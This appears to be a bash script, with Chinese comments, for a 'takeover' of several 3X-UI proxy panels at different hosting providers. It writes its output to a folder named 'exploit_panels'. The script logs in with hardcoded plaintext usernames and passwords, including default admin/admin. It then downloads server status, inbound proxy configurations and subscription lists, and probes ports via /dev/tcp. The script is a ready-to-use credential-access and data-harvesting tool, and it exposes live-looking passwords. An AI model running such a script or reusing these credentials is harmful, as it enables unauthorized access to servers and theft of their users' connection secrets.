#!/bin/bash
# 在 <IP> 上运行：对 3X-UI 面板做只读接管（登录 + 拉 inbounds / status / 订阅）
set -u
OUT=/root/02project/22tempfiles/exploit_panels
mkdir -p "$OUT"

P() {  # $1=tag $2=base $3=user $4=pass
  <REDACTED> tag="$1" base="$2" u="$3" p="$4"
  local jar="$OUT/${tag}.jar"
  rm -f "$jar"
  # 登录页探测
  local pg; pg=$(curl -skL -m 25 -c "$jar" "$base" -o "$OUT/${tag}_login.html" -w "%{http_code}")
  local lj; lj=$(curl -skL -m 25 -b "$jar" -c "$jar" -X POST "${base}login" -H "Content-Type: application/json" \
      -d "{\"username\":\"$u\",\"password\":\"$p\"}" -w "\n[HTTP %{http_code}]")
  echo "===== $tag base=$base user=$u page=$pg ====="
  echo "$lj" | sed -n '1,6p'
  case "$lj" in
    *'"success":true'*|*'"success": true'*)
      echo ">>> LOGIN_OK $tag"
      for api in "panel/api/server/status" "panel/api/inbounds/list" "panel/api/inbounds/sub/getSubList"; do
        echo "----- GET $api -----"
        curl -skL -m 25 -b "$jar" -c "$jar" "$base$api" | sed -n '1,40p'
        echo
      done
      ;;
    *) echo ">>> LOGIN_FAIL $tag" ;;
  esac
  echo
}

P "dmit179"   "<URL>" "uEhvygFC" "bLbrmr3sLwQuwUsSbn3z"
P "dmit64"    "<URL>"  "uEhvygFC" "bLbrmr3sLwQuwUsSbn3z"
P "racknerd"  "<URL>"    "racknerd" "RN_admin_9844_Pass"
P "s1_192255" "<URL>" "admin" "admin"
P "akile"     "<URL>"   "admin" "Nw835fXQu_BV9nmU"
P "666cloud"  "<URL>" "admin" "8Pc6GxY1Lk2-VHu4"
P "iij"       "<URL>" "admin" "r0pj0F1yy31vk7kn"
P "iij2087"   "<URL>"                     "admin" "r0pj0F1yy31vk7kn"
echo "##### CONNECTIVITY #####"
for t in "<IP> 51955" "<IP> 51955" "<IP> 54840" "<IP> 60357" "<IP> 58839" "666clouds.<OWNER_NAME>.com 45705" "<IP> 56512" "<IP> 2087"; do
  set -- $t
  echo "--- $1:$2"; timeout 10 bash -c "echo > /dev/tcp/$1/$2" 2>&1 && echo "  TCP OPEN" || echo "  TCP CLOSED/UNREACHABLE"
done
echo "PANELS_DONE"
